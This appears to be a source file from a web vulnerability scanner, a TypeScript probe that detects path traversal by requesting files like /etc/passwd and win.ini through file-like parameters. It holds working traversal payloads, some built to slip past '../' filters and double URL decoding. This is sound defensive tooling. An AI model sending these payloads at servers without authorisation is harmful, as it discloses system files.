import { randomBytes } from "node:crypto";
import type { Vulnerability } from "../types";
import type { InjectionPoint, ProbeContext } from "./context";
import { buildFinding } from "./shared";

const FILE_PARAM =
  /^(?:file|filename|filepath|path|page|template|tpl|theme|view|include|inc|doc|docs|document|download|dl|dir|folder|load|read|lang|locale|img|image|attachment|report)$/i;
const FILE_VALUE = /\.[a-z][a-z0-9]{1,4}$/i;

/** Quantifiers are bounded so each pattern stays linear on a hostile page. */
const PASSWD_ROOT = /(?:^|[\s>"'`]|\\n)root:[^:\s]{0,64}:0:0:/;
const PASSWD_OTHER =
  /(?:[\s>"'`]|\\n)(?!root:)[a-z_][a-z0-9_-]{0,31}:[^:\s]{0,64}:\d{1,6}:\d{1,6}:/;

function readsPasswd(body: string): boolean {
  return PASSWD_ROOT.test(body) && PASSWD_OTHER.test(body);
}
function readsWinIni(body: string): boolean {
  return /\[fonts\]/i.test(body) && /\[extensions\]/i.test(body);
}

const UP = "../".repeat(8);

/** `file` is what a control request swaps for a name that cannot exist. */
const PAYLOADS = [
  { value: `${UP}etc/passwd`, file: "passwd", reads: readsPasswd },
  { value: "/etc/passwd", file: "passwd", reads: readsPasswd },
  // Survives a filter that removes "../" once.
  {
    value: `${"....//".repeat(8)}etc/passwd`,
    file: "passwd",
    reads: readsPasswd,
  },
  // Survives a filter that runs before a second URL decode.
  {
    value: `${"..%2f".repeat(8)}etc%2fpasswd`,
    file: "passwd",
    reads: readsPasswd,
  },
  {
    value: `${"..\\".repeat(8)}windows\\win.ini`,
    file: "win.ini",
    reads: readsWinIni,
  },
];

function looksLikeFile({ param, value }: InjectionPoint): boolean {
  return FILE_PARAM.test(param) || FILE_VALUE.test(value);
}

/**
 * Asks a parameter that names a file for one every system has. Reported only
 * when that file comes back, was not on the page for the parameter's own value
 * and does not come back for a file that cannot exist: a tutorial that prints
 * /etc/passwd shows it every time.
 */
export async function checkPathTraversalProbe(
  ctx: ProbeContext,
): Promise<Vulnerability[]> {
  const findings: Vulnerability[] = [];
  for (const point of ctx.claim("path-traversal", looksLikeFile)) {
    const ask = (value: string) => ctx.send("path-traversal", point, value);
    const own = await ask(point.value);
    if (!own) continue;
    for (const { value, file, reads } of PAYLOADS) {
      if (reads(own.body)) continue;
      const answer = await ask(value);
      if (!answer || !reads(answer.body)) continue;
      const missing = `vr${randomBytes(4).toString("hex")}`;
      const control = await ask(value.replace(file, missing));
      if (!control || reads(control.body)) break;
      const { origin, pathname } = new URL(point.url);
      const finding = buildFinding(
        "path-traversal-file-read",
        `${origin}${pathname}`,
        point.param,
        `Requesting ${origin}${pathname} with ${point.param}=${value} returned the contents of the server's own ${file === "passwd" ? "/etc/passwd" : "win.ini"}. The same request for a file that does not exist did not.`,
        97,
        "Active file read probe (GET parameter)",
      );
      if (finding) findings.push(finding);
      break;
    }
  }
  return findings;
}
